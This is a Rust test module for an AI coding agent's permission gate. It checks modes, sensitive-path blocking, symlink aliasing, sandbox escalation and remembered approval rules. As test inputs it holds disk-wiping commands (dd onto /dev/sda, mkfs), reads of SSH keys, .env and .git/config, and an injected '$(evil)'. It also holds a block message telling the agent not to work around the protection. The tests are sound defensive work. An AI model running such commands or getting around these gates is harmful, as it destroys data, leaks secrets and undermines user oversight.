        let approver = ScriptedApprover::new(vec![]);
        for mode in [Mode::Manual, Mode::Plan, Mode::Bypass] {
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            for command in [
                "find -O2 . -path ./.git -prune -o -print",
                r"find . -newermt '2024-01-01' -path ./.git -prune -o -print",
                "grep -rn '.env' src",
                "grep -e './.git/config' docs",
                "grep --include='*.rs' -rn '.env*' .",
                "rg -n '.env' .",
                "rg -g '!**/.git/*' TODO .",
                "rg --glob='!**/.git/*' TODO .",
                "du -sh --exclude=./.git .",
                "tree -I .git",
                "tree -aI .git",
                "tree -L2 -I .git",
                "tree --fromfile -I .git paths.txt",
                "echo .env",
            ] {
                for sandbox_auto_allow in [false, true] {
                    assert_eq!(
                        p.check_call("bash", &bash(command), 0, sandbox_auto_allow)
                            .await,
                        allowed_in(mode, sandbox_auto_allow),
                        "{mode:?}: {command}"
                    );
                }
            }
        }
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn tree_depth_suffixes_keep_match_patterns_exempt() {
        let approver = ScriptedApprover::new(vec![]);
        for mode in [Mode::Manual, Mode::Plan, Mode::Bypass] {
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            for command in [
                "tree -L2a -I .git .",
                "tree -L2h -I .git .",
                "tree -L2U -I .git .",
                "tree -L12ahU -I .git .",
                "tree -aL12hU -I .git .",
            ] {
                for sandbox_auto_allow in [false, true] {
                    assert_eq!(
                        p.check_call("bash", &bash(command), 0, sandbox_auto_allow)
                            .await,
                        allowed_in(mode, sandbox_auto_allow),
                        "{mode:?}: {command}"
                    );
                }
            }
        }
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn tree_option_boundaries_keep_sensitive_inputs_blocked() {
        let approver = ScriptedApprover::new(vec![]);
        for mode in [Mode::Manual, Mode::Plan, Mode::Bypass] {
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            for command in [
                "tree --fromfile -I -P .env",
                "tree --fromfile README.md -Ia -P .env",
                "tree --fromfile -- -P .env",
                "tree --fromfile -I .git README.md .env",
                "tree -Ia -P .git",
                "tree --fromfile README.md -La 1 -I -P .env",
                "tree --fromfile -L2ahU -I .git .env",
                "tree -L2P .git .",
                "tree --fromfile -L2aP .git .env",
                "tree --fromfile -L2ao .git .env",
            ] {
                for sandbox_auto_allow in [false, true] {
                    assert_eq!(
                        p.check_call("bash", &bash(command), 0, sandbox_auto_allow)
                            .await,
                        Err("bash: reading this sensitive path is blocked. Do not retry or work around the protection.".to_string()),
                        "{mode:?}: {command}"
                    );
                }
            }
        }
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn reader_arguments_remain_sensitive_reads() {
        let approver = ScriptedApprover::new(vec![]);
        for mode in [Mode::Manual, Mode::Bypass] {
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            for command in [
                "grep -f ./.git/config src",
                "grep --exclude-from=./.git/config -rn x .",
                "rg --ignore-file=./.git/config -n x .",
                "rg --pre 'cat ./.git/config' x .",
                "rg --future-flag ./.git/config",
                "du -X ./.git/config .",
                "du --files0-from=./.git/config",
                "tree --fromfile ./.git/config",
                "find . -files0-from ./.git/config",
                "sudo find . -files0-from ./.git/config",
                "xargs find . -files0-from ./.git/config",
            ] {
                for sandbox_auto_allow in [false, true] {
                    assert_eq!(
                        p.check_call("bash", &bash(command), 0, sandbox_auto_allow)
                            .await,
                        Err("bash: reading this sensitive path is blocked. Do not retry or work around the protection.".to_string()),
                        "{mode:?}: {command}"
                    );
                }
            }
        }
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn repo_metadata_access_is_not_a_sensitive_read() {
        let approver = ScriptedApprover::new(vec![]);
        for mode in [Mode::Manual, Mode::Plan, Mode::Bypass] {
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            for command in [
                "ls -l .git/config",
                "ls -la .git",
                "stat .git/config",
                "du -sh .git",
                "tree -L1 .git",
                "tree -L2a .git",
                "find .git",
                "find .git -maxdepth 1 -print",
                "find ./.git -path ./.git -prune -o -print",
                "find -f ./.git . -path ./.git -prune -o -print",
                "find . -path ./.git -newer ./.git/config -print",
                "find . -newer ./.git/config -print0",
                "tree -I --gitignore .git",
                "tree -I '-old*' -P .git .",
            ] {
                for sandbox_auto_allow in [false, true] {
                    assert_eq!(
                        p.check_call("bash", &bash(command), 0, sandbox_auto_allow)
                            .await,
                        allowed_in(mode, sandbox_auto_allow),
                        "{mode:?}: {command}"
                    );
                }
            }
        }
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn content_and_secret_metadata_stay_hard_blocked() {
        let approver = ScriptedApprover::new(vec![]);
        for mode in [Mode::Manual, Mode::Bypass] {
            let p = gate(mode, rules(&[], &[], &[]), approver.clone());
            for command in [
                "cat .git/config",
                "head -1 .git/config",
                "grep -rn branch .git",
                "du --files0-from=.git/config",
                "du -sX .git/config .",
                "tree --fromfile .git/config",
                "tree --gitignore .git",
                "tree -R -L 1 -H . .git",
                "tree --compress -- -o .git/config .",
                "find .git -files0-from .git/config",
                "find .git -exec cat '{}' ';'",
                "find .git -delete",
                "find .git -unknown -print",
                "tree -Ia -P .git",
                "ls -l .kloop/config.toml",
                "ls -l .env",
                "stat ~/.ssh/id_rsa",
                "ls -l .git/config; cat .env",
            ] {
                for sandbox_auto_allow in [false, true] {
                    assert_eq!(
                        p.check_call("bash", &bash(command), 0, sandbox_auto_allow)
                            .await,
                        Err("bash: reading this sensitive path is blocked. Do not retry or work around the protection.".to_string()),
                        "{mode:?}: {command}"
                    );
                }
            }
        }
        assert_eq!(approver.ask_count(), 0);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn sensitive_reads_follow_symlinks_to_the_canonical_target() {
        let root =
            std::env::temp_dir().join(format!("kloop-sensitive-read-link-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let secret_dir = root.join(".ssh");
        std::fs::create_dir_all(&secret_dir).unwrap();
        let secret = secret_dir.join("id_rsa");
        std::fs::write(&secret, "SENTINEL").unwrap();
        let alias = root.join("innocent.toml");
        std::os::unix::fs::symlink(&secret, &alias).unwrap();

        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once); 2]);
        let permissions = Permissions::new(
            Mode::Bypass,
            &rules(&[], &[], &[]),
            root.clone(),
            Some(approver.clone()),
        )
        .unwrap();
        assert!(
            permissions
                .check("read_file", &json!({"path": alias}), 0)
                .await
                .is_err()
        );
        assert!(
            permissions
                .check_call(
                    "bash",
                    &bash(&format!("cat {}", root.join("innocent.toml").display())),
                    0,
                    true,
                )
                .await
                .is_err()
        );
        assert_eq!(approver.ask_count(), 0);
        let _ = std::fs::remove_dir_all(root);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn missing_targets_follow_parent_symlinks_for_sensitive_and_deny_checks() {
        let root = std::env::temp_dir().join(format!(
            "kloop-sensitive-parent-link-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&root);
        let hooks = root.join(".git/hooks");
        std::fs::create_dir_all(&hooks).unwrap();
        std::os::unix::fs::symlink(&hooks, root.join("innocent")).unwrap();

        let approver = ScriptedApprover::new(vec![Decision::Deny]);
        let permissions = Permissions::new(
            Mode::Manual,
            &rules(&[], &[], &[]),
            root.clone(),
            Some(approver.clone()),
        )
        .unwrap();
        assert!(
            permissions
                .check("write_file", &file("innocent/pre-commit"), 0)
                .await
                .is_err()
        );
        let asked = approver.asked();
        assert_eq!(asked.len(), 1, "sensitive alias must not auto-allow");
        assert!(asked[0].description.contains("[sensitive path]"));
        assert!(asked[0].description.contains(".git/hooks/pre-commit"));

        let denied = Permissions::new(
            Mode::Manual,
            &rules(&[], &["write_file(.git/**)"], &[]),
            root.clone(),
            None,
        )
        .unwrap();
        let error = denied
            .check("write_file", &file("innocent/pre-commit"), 0)
            .await
            .unwrap_err();
        assert!(
            error.contains("blocked by a deny permission rule"),
            "{error}"
        );
        let _ = std::fs::remove_dir_all(root);
    }

    #[tokio::test]
    async fn bypass_skips_all_tool_approval_prompts() {
        let cases = [
            ("bash", bash("make install")),
            (
                "bash",
                bash("export QUERY=tools/query\n\"tools/query\" rename"),
            ),
            ("bash", bash("echo result > output.txt")),
            ("bash", bash("rm -rf build")),
            ("bash", bash("dd if=/dev/zero of=/dev/sda")),
            ("bash", bash("mkfs.ext4 /dev/sdb1")),
            ("bash", bash("shred output.txt")),
            ("write_file", file(".git/config")),
            (
                "edit_file",
                json!({"path": ".git/config", "old_string": "a", "new_string": "b"}),
            ),
            ("notebook_edit", json!({"notebook_path": ".git/note.ipynb"})),
            ("enter_worktree", json!({"path": "existing"})),
            ("exit_worktree", json!({"action": "remove"})),
            ("powershell", json!({"command": "Set-Content x y"})),
            (
                "powershell",
                json!({"command": r"Get-Content $env:USERPROFILE\.ssh\id_rsa"}),
            ),
            ("run_agent", json!({"prompt": "work"})),
            ("memory__create_entities", json!({})),
            (
                "read_mcp_resource",
                json!({"server": "fixture", "uri": "fixture://note"}),
            ),
        ];
        for ask_rules in [
            vec![],
            vec![
                "bash",
                "write_file",
                "edit_file",
                "notebook_edit",
                "enter_worktree",
                "exit_worktree",
                "powershell",
                "run_agent",
                "memory__create_entities",
                "read_mcp_resource",
            ],
        ] {
            let approver = ScriptedApprover::new(vec![]);
            for approver_available in [true, false] {
                let permissions = Permissions::new(
                    Mode::Bypass,
                    &rules(&[], &[], &ask_rules),
                    test_cwd(),
                    approver_available.then(|| approver.clone() as Arc<dyn Approver>),
                )
                .unwrap();
                for (name, input) in &cases {
                    for sandbox_auto_allow in [false, true] {
                        // plan 285：bypass 下 bash 也不进沙箱。
                        assert_eq!(
                            permissions
                                .check_call(name, input, 1, sandbox_auto_allow)
                                .await,
                            allowed_verdict(false),
                            "{name}: {input}, ask={ask_rules:?}, approver={approver_available}, sandbox={sandbox_auto_allow}"
                        );
                    }
                }
            }
            assert_eq!(approver.asked(), vec![]);
        }
    }

    #[tokio::test]
    async fn bypass_cannot_override_whole_tool_deny_for_opaque_shells() {
        let approver = ScriptedApprover::new(vec![]);
        let permissions = gate(
            Mode::Bypass,
            rules(
                &["bash", "powershell"],
                &["bash", "powershell"],
                &["bash", "powershell"],
            ),
            approver.clone(),
        );
        for (name, input) in [
            ("bash", bash("echo ${VALUE:-default} > output.txt")),
            ("powershell", json!({"command": "Set-Content x y"})),
        ] {
            let error = permissions.check(name, &input, 0).await.unwrap_err();
            assert!(
                error.contains("blocked by a deny permission rule"),
                "{error}"
            );
        }
        assert_eq!(approver.asked(), vec![]);
    }

    // ── layer 6: ask rules ──────────────────────────────────────────────

    #[tokio::test]
    async fn ask_rules_override_allow_and_are_not_cached() {
        let approver = ScriptedApprover::new(vec![
            Decision::Allow(ApprovalScope::Once),
            Decision::Allow(ApprovalScope::Once),
        ]);
        let p = gate(
            Mode::Manual,
            rules(&["bash(cargo *)"], &[], &["bash(cargo publish *)"]),
            approver.clone(),
        );
        assert!(
            ok(&p, "bash", bash("cargo build")).await,
            "allow rule covers build"
        );
        assert!(ok(&p, "bash", bash("cargo publish --dry-run")).await);
        assert!(ok(&p, "bash", bash("cargo publish --dry-run")).await);
        assert_eq!(approver.ask_count(), 2, "ask rule confirms every time");
        assert!(approver.asked().iter().all(|r| r.remember_rules.is_none()));
    }

    // ── layers 10/11: contained writes and allow rules ──────────────────

    /// The contained-writes layer is not a mode: plain `manual` runs a
    /// structured write that lands inside the cwd without asking, because
    /// dispatch already froze that target. Nothing else rides along — an
    /// escaping path and bash both still ask.
    #[tokio::test]
    async fn manual_auto_allows_contained_writes_inside_cwd_only() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&p, "write_file", file("src/main.rs")).await);
        assert!(
            ok(
                &p,
                "edit_file",
                json!({"path": "README.md", "old_string": "a", "new_string": "b"})
            )
            .await
        );
        assert!(
            !ok(&p, "write_file", file("/etc/hosts")).await,
            "outside cwd still asks"
        );
        assert!(
            !ok(&p, "write_file", file("../other/f.txt")).await,
            ".. escape still asks"
        );
        assert!(
            !ok(&p, "bash", bash("make build")).await,
            "bash is not a contained write"
        );
        assert_eq!(approver.ask_count(), 3);
    }

    /// The one layer above containment a user is expected to reach for: an
    /// `ask` rule puts every edit back in front of the human, every time, with
    /// nothing remembered. It is the whole of what a separate accept-edits
    /// mode was ever worth, in one config line — which is why there is no such
    /// mode.
    #[tokio::test]
    async fn an_ask_rule_outranks_containment_and_never_caches() {
        let approver = ScriptedApprover::new(vec![
            Decision::Allow(ApprovalScope::Once),
            Decision::Allow(ApprovalScope::Once),
        ]);
        let p = gate(
            Mode::Manual,
            rules(&[], &[], &["edit_file(**)"]),
            approver.clone(),
        );
        let edit = json!({"path": "src/main.rs", "old_string": "a", "new_string": "b"});
        assert!(ok(&p, "edit_file", edit.clone()).await);
        assert!(ok(&p, "edit_file", edit).await, "and again the next time");
        assert_eq!(approver.ask_count(), 2);
        assert!(
            approver.asked().iter().all(|r| r.remember_rules.is_none()),
            "an ask rule offers nothing to remember"
        );
        // Scoped like any other rule: the write tool it does not name stays
        // contained.
        assert!(ok(&p, "write_file", file("src/main.rs")).await);
        assert_eq!(approver.ask_count(), 2);
    }

    /// A `rebased` gate re-anchors containment: relative and in-tree writes
    /// for the NEW cwd (a worktree) auto-allow, while a path that was inside
    /// the OLD cwd now falls outside and asks — the sub-agent can't silently
    /// write the main tree just because its parent could.
    #[tokio::test]
    async fn rebased_reanchors_contained_writes_onto_the_new_cwd() {
        let approver = ScriptedApprover::new(vec![]);
        let parent = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        let worktree = std::fs::canonicalize(std::env::temp_dir()).unwrap();
        let sub = parent.for_workspace(crate::project::WorkspaceIdentity::resolve(&worktree));
        assert!(
            ok(
                &sub,
                "write_file",
                file(&worktree.join("src/main.rs").to_string_lossy())
            )
            .await,
            "a write inside the worktree auto-allows"
        );
        assert!(
            ok(&sub, "write_file", file("src/main.rs")).await,
            "a relative write resolves against the worktree and auto-allows"
        );
        assert!(
            !ok(
                &sub,
                "write_file",
                file(&test_cwd().join("src/main.rs").to_string_lossy())
            )
            .await,
            "the parent's tree is now outside cwd and asks"
        );
        assert_eq!(approver.ask_count(), 1);
    }

    #[tokio::test]
    async fn allow_rules_match_tool_bash_prefix_and_path_glob() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(
            Mode::Manual,
            rules(
                &[
                    "edit_file",
                    "bash(cargo *)",
                    "write_file(/elsewhere/src/**)",
                    "bash(make)",
                ],
                &[],
                &[],
            ),
            approver.clone(),
        );
        assert!(
            ok(
                &p,
                "edit_file",
                json!({"path": "any.rs", "old_string": "a", "new_string": "b"})
            )
            .await
        );
        assert!(ok(&p, "bash", bash("cargo test --all")).await);
        assert!(
            ok(&p, "bash", bash("cargo build && ls")).await,
            "readonly segment rides along"
        );
        assert!(
            ok(&p, "bash", bash("make")).await,
            "exact rule matches bare command"
        );
        // A path glob only has anything left to say outside the cwd: an
        // in-cwd write is contained and never reaches the allow layer.
        assert!(ok(&p, "write_file", file("/elsewhere/src/deep/mod.rs")).await);
        assert_eq!(approver.ask_count(), 0);

        assert!(
            !ok(&p, "bash", bash("make clean")).await,
            "exact rule is exact"
        );
        assert!(
            !ok(&p, "bash", bash("cargo build && make clean")).await,
            "one uncovered segment asks"
        );
        assert!(
            !ok(&p, "write_file", file("/elsewhere/docs/x.md")).await,
            "glob scope holds"
        );
        assert!(
            !ok(&p, "bash", bash("cargo $(evil)")).await,
            "opaque never matches allow"
        );
        assert_eq!(
            approver.ask_count(),
            4,
            "未知参数不能匹配 allow，走审批（plan 284 前是硬拒）"
        );
    }

    // ── layer 12: session cache and remember payloads ──────────────────

    #[tokio::test]
    async fn allow_session_caches_two_word_prefix() {
        let approver =
            ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::WorkspaceSession)]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        let before = p.capability_epoch();
        assert!(ok(&p, "bash", bash("git commit -m one")).await);
        let after_grant = p.capability_epoch();
        assert_eq!(
            after_grant,
            PermissionCapabilityEpoch {
                workspace_session: before.workspace_session + 1,
                ..before
            }
        );
        assert!(
            ok(&p, "bash", bash("git commit --amend")).await,
            "same two-word prefix cached"
        );
        assert_eq!(approver.ask_count(), 1);
        // different second word → asks again (script exhausted → deny)
        assert!(!ok(&p, "bash", bash("git rebase main")).await);
        assert_eq!(approver.ask_count(), 2);
    }

    #[tokio::test]
    async fn project_grant_is_durable_first_and_live_across_workspace_views() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let writer = ScriptedWriter::succeeding();
        let base = gate_with_writer(Mode::Manual, approver.clone(), writer.clone());
        let worktree = base.for_workspace(crate::project::WorkspaceIdentity::ephemeral(
            PathBuf::from("/work/tree"),
        ));
        let before = base.capability_epoch();

        assert!(ok(&worktree, "bash", bash("cargo build")).await);
        assert_eq!(
            writer.calls.lock().unwrap().as_slice(),
            &[vec!["bash(cargo build *)".to_string()]]
        );
        assert_eq!(base.project.snapshot().revision, 1);
        assert_eq!(base.capability_epoch().project, before.project + 1);
        assert!(
            ok(&base, "bash", bash("cargo build --release")).await,
            "the base workspace sees a successfully published project rule"
        );
        assert_eq!(approver.ask_count(), 1);
    }

    #[tokio::test]
    async fn failed_project_persistence_allows_once_without_publishing() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let writer = ScriptedWriter::failing();
        let permissions = gate_with_writer(Mode::Manual, approver.clone(), writer);

        let notice = permissions
            .check("bash", &bash("cargo build"), 0)
            .await
            .unwrap()
            .notice
            .expect("persistence failure must be visible");
        assert!(notice.message.contains("not saved"));
        assert_eq!(
            permissions.project.snapshot(),
            ProjectPolicySnapshot::empty()
        );
        assert!(
            permissions
                .check("bash", &bash("cargo build --release"), 0)
                .await
                .is_err(),
            "the failed grant must not enter project policy or session cache"
        );
        assert_eq!(approver.ask_count(), 2);
    }

    /// Plan 144 (user, 2026-09-14: 「加了很多的 bash_script_no_sandbox,都命不
    /// 中,完全没意义了」). A trailing `2>&1` used to sink the whole script into
    /// the verbatim path, so a project that had already allowed `go test` was
    /// asked again on every test run — and the answer it wrote down was 200
    /// bytes of one-off command text that never matched anything again. The
    /// redirect moves a stream, not a file, so the argv is unchanged by it.
    #[tokio::test]
    async fn a_stream_only_redirect_keeps_the_prefix_rule_working() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(
            Mode::Manual,
            rules(&["bash(go test *)"], &[], &[]),
            approver.clone(),
        );
        assert!(
            ok(
                &p,
                "bash",
                bash("cd sub && go test ./pkg -count=1 2>&1 | tail -3")
            )
            .await
        );
        assert_eq!(
            approver.ask_count(),
            0,
            "`cd` and `tail` are read-only segments; `go test` is what the rule is about"
        );

        // With no rule yet, what `p` writes is the reusable prefix — the same
        // rule the same command without the redirect would have produced.
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let writer = ScriptedWriter::succeeding();
        let p = gate_with_writer(Mode::Manual, approver.clone(), writer.clone());
        assert!(
            ok(
                &p,
                "bash",
                bash("cd sub && go test ./pkg -run 'X(Y)' 2>&1 | tail -3")
            )
            .await
        );
        assert_eq!(
            writer.calls.lock().unwrap().as_slice(),
            [vec!["bash(go test *)".to_string()]],
            "one prefix rule, not the whole command"
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn log_wrappers_persist_command_and_write_scopes_across_sessions() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let writer = ScriptedWriter::succeeding();
        let p = gate_with_writer(Mode::Manual, approver.clone(), writer.clone());
        let input = json!({
            "command": "cd /tmp && make check > /tmp/kloop-check.log 2>&1; echo \"EXIT:$?\" >> /tmp/kloop-check.log; tail -5 /tmp/kloop-check.log"
        });
        assert!(ok(&p, "bash", input).await);
        assert!(
            approver.asked()[0]
                .approval_scopes
                .contains(&ApprovalScope::Project)
        );
        let stored = writer.calls.lock().unwrap()[0].clone();
        let directory =
            PathFacts::gather_with_resolved(Path::new("/tmp/kloop-check.log"), &test_cwd(), None)
                .normalized
                .parent()
                .unwrap()
                .display()
                .to_string();
        assert_eq!(
            stored,
            vec![
                "bash(make check *)".to_string(),
                format!("bash_write({directory}/**)")
            ]
        );

        let next_approver = ScriptedApprover::new(vec![]);
        let restarted = gate(
            Mode::Manual,
            PermissionRules {
                allow: stored,
                ..Default::default()
            },
            next_approver.clone(),
        );
        assert!(ok(&restarted, "bash", json!({
            "command": "make check extra=1 > /tmp/kloop-next.log 2>&1; echo \"EXIT:${?}\" >> /tmp/kloop-next.log; tail -8 /tmp/kloop-next.log"
        })).await);
        assert_eq!(next_approver.asked(), vec![]);
        assert!(
            !ok(
                &restarted,
                "bash",
                bash("make install > /tmp/kloop-next.log")
            )
            .await
        );
        assert!(
            !ok(
                &restarted,
                "bash",
                bash("make check > /elsewhere/kloop-next.log")
            )
            .await
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn log_wrappers_persist_escalation_with_separate_write_consent() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let writer = ScriptedWriter::succeeding();
        let p = gate_with_writer(Mode::Manual, approver.clone(), writer.clone());
        let command = "make check > /tmp/kloop-escalate.log 2>&1; echo \"EXIT:$?\" >> /tmp/kloop-escalate.log";
        assert_eq!(
            p.escalate_sandbox(command, None, 0).await.outcome,
            EscalationOutcome::Approved(EscalationApproval::User)
        );
        let stored = writer.calls.lock().unwrap()[0].clone();
        assert!(
            stored
                .iter()
                .any(|rule| rule.starts_with("sandbox_escalate_write("))
        );
        let next_approver = ScriptedApprover::new(vec![]);
        let restarted = gate(
            Mode::Manual,
            PermissionRules {
                allow: stored,
                ..Default::default()
            },
            next_approver.clone(),
        );
        assert!(restarted.sandbox_escalation_remembered(
            "make check jobs=2 > /tmp/kloop-escalate-next.log; echo \"EXIT:$?\" >> /tmp/kloop-escalate-next.log"));
        assert!(
            !restarted.sandbox_escalation_remembered("make check > /elsewhere/kloop-escalate.log")
        );
        assert!(
            !ok(
                &restarted,
                "bash",
                bash("make check > /tmp/kloop-escalate.log")
            )
            .await
        );
        assert_eq!(next_approver.ask_count(), 1);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn cwd_directory_targets_offer_no_reusable_bash_write_grant() {
        let cwd = std::fs::canonicalize(test_cwd()).unwrap();
        let outside = cwd.parent().unwrap().join("other/src/main.rs");
        for target in [".", "./", "logs/..", cwd.to_str().unwrap()] {
            let command = format!("make check > '{target}'");
            let call = CallFacts::gather("bash", &bash(&command), &test_cwd(), None);
            assert!(remember_payload("bash", &call).is_none(), "{target}");
            let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
            let writer = ScriptedWriter::succeeding();
            let p = gate_with_writer(Mode::Manual, approver.clone(), writer.clone());
            assert!(ok(&p, "bash", bash(&command)).await, "{target}");
            assert!(!ok(&p, "bash", bash(&command)).await, "{target}");
            assert!(
                !ok(
                    &p,
                    "bash",
                    bash(&format!("make check > '{}'", outside.display()))
                )
                .await,
                "{target}"
            );
            let requests = approver.asked();
            assert_eq!(requests.len(), 3, "{target}");
            for request in &requests[..2] {
                assert_eq!(
                    request.approval_scopes,
                    vec![ApprovalScope::Once],
                    "{target}"
                );
                assert!(request.remember_rules.is_none(), "{target}");
            }
            assert!(writer.calls.lock().unwrap().is_empty(), "{target}");
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn cwd_directory_targets_offer_no_project_escalation_or_directory_memory() {
        let cwd = std::fs::canonicalize(test_cwd()).unwrap();
        let outside = cwd.parent().unwrap().join("other/src/main.rs");
        for target in [".", "./", "logs/..", cwd.to_str().unwrap()] {
            let command = format!("make check > '{target}'");
            assert!(
                escalation_remember_payload(&command, &test_cwd(), None).is_none(),
                "{target}"
            );
            let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
            let writer = ScriptedWriter::succeeding();
            let p = gate_with_writer(Mode::Manual, approver.clone(), writer.clone());
            assert_eq!(
                p.escalate_sandbox(&command, None, 0).await.outcome,
                EscalationOutcome::Approved(EscalationApproval::User),
                "{target}"
            );
            assert!(
                !approver.asked()[0]
                    .approval_scopes
                    .contains(&ApprovalScope::Project),
                "{target}"
            );
            assert!(!p.sandbox_escalation_remembered(&command), "{target}");
            let sibling = format!("make check > '{}'", outside.display());
            assert!(!p.sandbox_escalation_remembered(&sibling), "{target}");
            assert_eq!(
                p.escalate_sandbox(&sibling, None, 0).await.outcome,
                EscalationOutcome::Declined,
                "{target}"
            );
            assert_eq!(approver.ask_count(), 2, "{target}");
            assert!(writer.calls.lock().unwrap().is_empty(), "{target}");
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn cwd_root_log_project_rules_stay_within_the_canonical_directory() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let writer = ScriptedWriter::succeeding();
        let p = gate_with_writer(Mode::Manual, approver, writer.clone());
        assert!(
            ok(
                &p,
                "bash",
                json!({
                    "command": "make check > check.log"
                })
            )
            .await
        );
        let directory = std::fs::canonicalize(test_cwd()).unwrap();
        let stored = writer.calls.lock().unwrap()[0].clone();
        assert_eq!(
            stored,
            vec![
                "bash(make check *)".to_string(),
                format!("bash_write({}/**)", directory.display())
            ]
        );
        let approver = ScriptedApprover::new(vec![]);
        let restarted = gate(
            Mode::Manual,
            PermissionRules {
                allow: stored,
                ..Default::default()
            },
            approver.clone(),
        );
        for target in ["next.log", "logs/next.log"] {
            assert!(
                ok(
                    &restarted,
                    "bash",
                    json!({"command": format!("make check jobs=2 > {target}")})
                )
                .await
            );
        }
        let outside = directory.parent().unwrap().join("outside.log");
        assert!(
            !ok(
                &restarted,
                "bash",
                json!({"command": format!("make check > {}", outside.display())})
            )
            .await
        );
        assert_eq!(approver.ask_count(), 1);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn cwd_root_log_escalation_rules_stay_within_the_canonical_directory() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let writer = ScriptedWriter::succeeding();
        let p = gate_with_writer(Mode::Manual, approver, writer.clone());
        assert_eq!(
            p.escalate_sandbox("make check > check.log", None, 0)
                .await
                .outcome,
            EscalationOutcome::Approved(EscalationApproval::User)
        );
        let directory = std::fs::canonicalize(test_cwd()).unwrap();
        let stored = writer.calls.lock().unwrap()[0].clone();
        assert_eq!(
            stored,
            vec![
                "sandbox_escalate(make check *)".to_string(),
                format!("sandbox_escalate_write({}/**)", directory.display())
            ]
        );
        let approver = ScriptedApprover::new(vec![]);
        let restarted = gate(
            Mode::Manual,
            PermissionRules {
                allow: stored,
                ..Default::default()
            },
            approver.clone(),
        );
        assert!(restarted.sandbox_escalation_remembered("make check jobs=2 > next.log"));
        let outside = directory.parent().unwrap().join("outside.log");
        let command = format!("make check > {}", outside.display());
        assert!(!restarted.sandbox_escalation_remembered(&command));
        assert_eq!(
            restarted.escalate_sandbox(&command, None, 0).await.outcome,
            EscalationOutcome::Declined
        );
        assert_eq!(approver.ask_count(), 1);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn cwd_root_log_session_keys_include_the_canonical_directory() {
        let directory = std::fs::canonicalize(test_cwd()).unwrap();
        let call = CallFacts::gather("bash", &bash("make check > check.log"), &test_cwd(), None);
        assert_eq!(
            remember_payload("bash", &call).unwrap().signatures,
            vec![
                "bash:make check".to_string(),
                format!("bash-write:{}", directory.display())
            ]
        );
        assert_eq!(
            escalation_remember_payload("make check > check.log", &test_cwd(), None)
                .unwrap()
                .signatures,
            vec![
                "sandbox_escalate:make check".to_string(),
                format!("sandbox_escalate-write:{}", directory.display())
            ]
        );
        let approver =
            ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::WorkspaceSession)]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&p, "bash", bash("make check > check.log")).await);
        assert!(ok(&p, "bash", bash("make check jobs=2 > next.log")).await);
        let outside = directory.parent().unwrap().join("outside.log");
        let command = format!("make check > {}", outside.display());
        assert!(!ok(&p, "bash", bash(&command)).await);
        assert_eq!(approver.ask_count(), 2);
        // Leaving the sandbox is remembered for the project only (plan 283).
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let p = gate_with_writer(Mode::Manual, approver.clone(), ScriptedWriter::succeeding());
        assert_eq!(
            p.escalate_sandbox("make check > check.log", None, 0)
                .await
                .outcome,
            EscalationOutcome::Approved(EscalationApproval::User)
        );
        assert!(p.sandbox_escalation_remembered("make check jobs=2 > next.log"));
        assert!(!p.sandbox_escalation_remembered(&command));
        assert!(
            p.fresh_session()
                .sandbox_escalation_remembered("make check > next.log"),
            "a project rule outlives the session"
        );
        for tool in ["bash", "sandbox_escalate"] {
            let call = CallFacts::gather(
                "bash",
                &bash("make check > /check.log"),
                Path::new("/"),
                None,
            );
            let remember = if tool == "bash" {
                remember_payload(tool, &call)
            } else {
                escalation_remember_payload("make check > /check.log", Path::new("/"), None)
            };
            assert!(
                remember.is_none(),
                "{tool}: filesystem root must not be suggested"
            );
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn cwd_root_log_legacy_wildcards_only_cover_canonical_cwd_targets() {
        let directory = std::fs::canonicalize(test_cwd()).unwrap();
        let outside = directory.parent().unwrap().join("outside.log");
        let command = format!("make check > {}", outside.display());
        for pattern in ["*", "**"] {
            let approver = ScriptedApprover::new(vec![]);
            let p = gate(
                Mode::Manual,
                rules(
                    &[
                        "bash(make check *)",
                        &format!("bash_write({pattern})"),
